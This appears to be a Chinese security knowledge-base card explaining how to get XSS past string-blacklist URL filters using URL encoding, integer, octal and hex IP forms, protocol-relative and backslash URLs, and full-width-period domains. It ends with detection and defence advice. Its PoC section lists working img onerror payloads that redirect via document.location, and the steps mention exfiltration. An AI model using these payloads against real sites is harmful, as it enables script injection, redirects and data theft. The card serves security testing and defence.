---
id: web-generic-xss-url-filter-bypass-ip-encoding
title: XSS 绕过 URL 地址过滤：URL 编码、十进制/八进制/十六进制 IP、协议相对 //、反斜杠 \\\\ 与中文句号域名
type: scenario
domain: web
path: web/generic/xss
technique: xss-url-filter-bypass-notation
tags:
- xss
- filter-bypass
- url-encoding
- ip-notation
- protocol-relative
- dom
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T13:02:47+08:00'
  notes: 已对照原文『过滤url地址』逐项核对：URL 编码 %77%77%77...、十进制 2130706433、八进制 0177.0.0.01、hex 0x7f.0x0.0x0.0x1、协议相对 //www.baidu.com、反斜杠 \\（Windows file / Linux 当前域协议，原文 2 张 GIF）、中文句号域名 http://www。baidu。com 均与原文一致。dedup 复核：top related 为另卡 unescape 外链 script / 字符编码绕过，均非同一 sink/写法，保留；无 URL/来源。
url: /docs/web/generic/xss/web-generic-xss-url-filter-bypass-ip-encoding/
draft: false
kb_aliases:
- XSS URL 过滤绕过
- 十进制 IP XSS
- 八进制 IP XSS
- 十六进制 IP XSS
- 协议相对 URL XSS
- 中文句号域名绕过
- 反斜杠协议相对
---

## 一句话结论

当 XSS 过滤器拦截 URL / 协议关键字（`http://`、`//`、域名或 IP 字面量）时，可用浏览器能解析、但不含被禁字面量的等价 URL 写法：URL 编码（`http://%77%77%77%2e...`）、整数 IP（十进制 `2130706433`、八进制 `0177.0.0.01`、十六进制 `0x7f.0x0.0x0.0x1`）、协议相对 `//host`、反斜杠 `\\`（Windows 下当 file 协议、Linux 下沿当前域协议）与中文句号 `。` 域名（浏览器自动转成 `.`）。

## 原理

- 过滤发生在源码字符串层，`document.location=...` 的 URL 是运行时由浏览器解析的，两者对字符串的理解不一致。
- URL 编码：`%77%77%77%2e%62%61%69%64%75%2e%63%6f%6d` 解码后是 `www.baidu.com`；原文 payload 为 `document.location=\`http://%77%77%77%2e%62%61%69%64%75%2e%63%6f%6d/\``。
- 整数 IP：`http://2130706433/`（十进制 = 127.0.0.1）、`http://0177.0.0.01/`（八进制）、`http://0x7f.0x0.0x0.0x1/`（十六进制）都是浏览器认可的等价 IP 表示。
- 协议相对：`//www.baidu.com` 省略 scheme，继承当前页面协议，不需要写 `http://`。
- 反斜杠 `\\`：原文演示 `\\` 在 Windows 下被当作 path 写法（file 协议），在 Linux 下才是当前域协议（原文配 2 张 GIF 截图）。
- 中文句号：域名里的 `。` 浏览器会自动转成 `.`（原文：在域名中输入中文句号浏览器会自动转化成英文的逗号/点），`http://www。baidu。com` 即跳转到百度。

## 触发条件

- 存在能执行 JS 的 XSS 注入点（事件属性等）；
- 过滤器只做字符串黑名单（拦 `http://`、`//`、域名或 IP 字面量），不做 URL 解析级校验；
- 目标浏览器接受该 URL 变体。

## 利用步骤

1. 找到注入点并确认过滤拦的是 `http://`、`//` 还是域名。
2. 按被拦点替换：
   - 拦 `://` → 用协议相对 `//host/path` 或 `\\host\path`；
   - 拦 IP/域名字面量 → `http://2130706433/`、`http://0177.0.0.01/`、`http://0x7f.0x0.0x0.0x1/`；
   - 拦 `.` 或域名 → 中文句号 `http://www。baidu。com` 或 URL 编码 `http://%77%77%77%2e...`。
3. 在 `document.location=...` / 事件属性中触发跳转或外带。

## PoC

```html
<img src="x" onerror=document.location=`http://%77%77%77%2e%62%61%69%64%75%2e%63%6f%6d/`>
<img src="x" onerror=document.location=`http://2130706433/`>
<img src="x" onerror=document.location=`http://0177.0.0.01/`>
<img src="x" onerror=document.location=`http://0x7f.0x0.0x0.0x1/`>
<img src="x" onerror=document.location=`//www.baidu.com`>
<img src="x" onerror="document.location=`http://www。baidu。com`">
```

## 变体与关联

- 同一 IP 表示法在 SSRF 黑名单绕过的用法（不同 sink）：`web-generic-ssrf-ip-notation-blacklist-bypass`。
- XSS 用 unescape() 解码 URL 编码外链 script：`web-generic-xss-unescape-urlencoded-external-script-src-bypass`。
- 仅前端 URL 协议校验绕过（javascript: URI）：`web-generic-xss-client-side-url-protocol-check-bypass-kml-download-href`。
- 仅前端 URL 协议校验绕过：图层 Source URL 存 `javascript:` URI，下载链接 href 点击触发存储型 DOM XSS。
- `javascript:` 伪协议与 HTML 实体编码：`web-generic-xss-scriptless-execution-vectors`。

## 检测与防御

- 检测：请求/响应中出现整数 IP、`//`、`\\`、`。` 域名、`%xx` 编码 URL。
- 防御：在服务端对 URL 做解析级校验（scheme/host 白名单、拒绝非 http(s) 与内网地址）；输出做上下文编码；不要只依赖字符串黑名单；CSP 限制跳转与外链加载。
